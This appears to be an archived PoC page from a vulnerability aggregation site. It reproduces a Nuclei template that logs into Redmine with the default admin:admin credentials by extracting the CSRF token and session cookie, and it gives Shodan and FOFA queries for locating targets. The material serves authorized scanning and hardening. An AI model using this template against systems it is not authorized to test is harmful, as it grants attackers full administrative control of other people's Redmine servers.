---
title: 'redmine-default-login: Redmine - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: redmine
product: Redmine
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/redmine-default-login.yaml
biupoc_url: https://poc.biu.life/ti/6Ht9S-jr95jCI0J3hABeKDvjg1F3dvgXDHMaZ6-gJei3PnlW1Z084C1t2oH96TR9mo02QE0CkCejCmN0N7zihtXgrVRkz8M
references:
- https://pentest-tools.com/vulnerabilities-exploits/redmine-default-admin-credentials_29074
- https://www.redmineup.com/pages/help/redmine/first-login-to-redmine
- https://www.simplified.guide/redmine/default-password
- https://www.redmine.org/issues/12300
- https://s4e.io/tools/redmine-default-admin-credentials-scanner
- https://www.redmineadvisor.com/articles/5-minute/initial-setup/
- https://github.com/bitnami/containers/issues/23588
- https://www.redmine.org/projects/redmine/wiki/RedmineInstall
- https://accesschecker.net/en/brand/redmine
- https://cve.imfht.com/poc_detail/e13aa66077502c8c3b424f961241079486e2901a
---

# redmine-default-login: Redmine - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6Ht9S-jr95jCI0J3hABeKDvjg1F3dvgXDHMaZ6-gJei3PnlW1Z084C1t2oH96TR9mo02QE0CkCejCmN0N7zihtXgrVRkz8M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Redmine
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Redmine project management application was found to have been using the default administrator credentials (admin:admin). An attacker could have gained full administrative access to manage projects, users, and system settings.

## PoC

```yaml
id: redmine-default-login

info:
  name: Redmine - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected Redmine project management application was found to have been using the default administrator credentials (admin:admin). An attacker could have gained full administrative access to manage projects, users, and system settings.
  reference:
    - https://www.redmine.org/projects/redmine/wiki/RedmineInstall
    - https://www.simplified.guide/redmine/default-password
  metadata:
    verified: true
    max-request: 2
    vendor: redmine
    product: redmine
    shodan-query: 'http.title:"Redmine"'
    fofa-query: 'title="Redmine"'
  tags: redmine,default-login,aut,vuln

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Redmine", "authenticity_token")'
        condition: and

    extractors:
      - type: regex
        name: csrf_token
        part: body
        group: 1
        internal: true
        regex:
          - 'name="authenticity_token"[^>]+value="([^"]+)"'

      - type: regex
        name: session
        part: header
        group: 1
        internal: true
        regex:
          - 'Set-Cookie: (_redmine_session=[^;]+)'

  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Cookie: {{session}}

        authenticity_token={{url_encode(csrf_token)}}&username={{username}}&password={{password}}&login=Login

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
          - '!contains(to_lower(header), "/login")'
          - 'contains_any(to_lower(header), "/my/page", "/my/account", "redmine")'
          - 'contains(header, "_redmine_session")'
        condition: and
# digest: 4b0a0048304602210093ef8453e8b57f1b34bf1fe019a058bb943773b7185f43f5166d2ea9c29db316022100e956871a1f9387fa764805ef4b7a50626bd9549dfd83f4c566dd33e30d861a60:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_redmine-default-login-redmine-default-admin-credentials.yaml`](../../pocs/2026/2026_redmine-default-login-redmine-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/redmine-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/redmine-default-admin-credentials_29074
- https://www.redmineup.com/pages/help/redmine/first-login-to-redmine
- https://www.simplified.guide/redmine/default-password
- https://www.redmine.org/issues/12300
- https://s4e.io/tools/redmine-default-admin-credentials-scanner
- https://www.redmineadvisor.com/articles/5-minute/initial-setup/
- https://github.com/bitnami/containers/issues/23588
- https://www.redmine.org/projects/redmine/wiki/RedmineInstall
- https://accesschecker.net/en/brand/redmine
- https://cve.imfht.com/poc_detail/e13aa66077502c8c3b424f961241079486e2901a
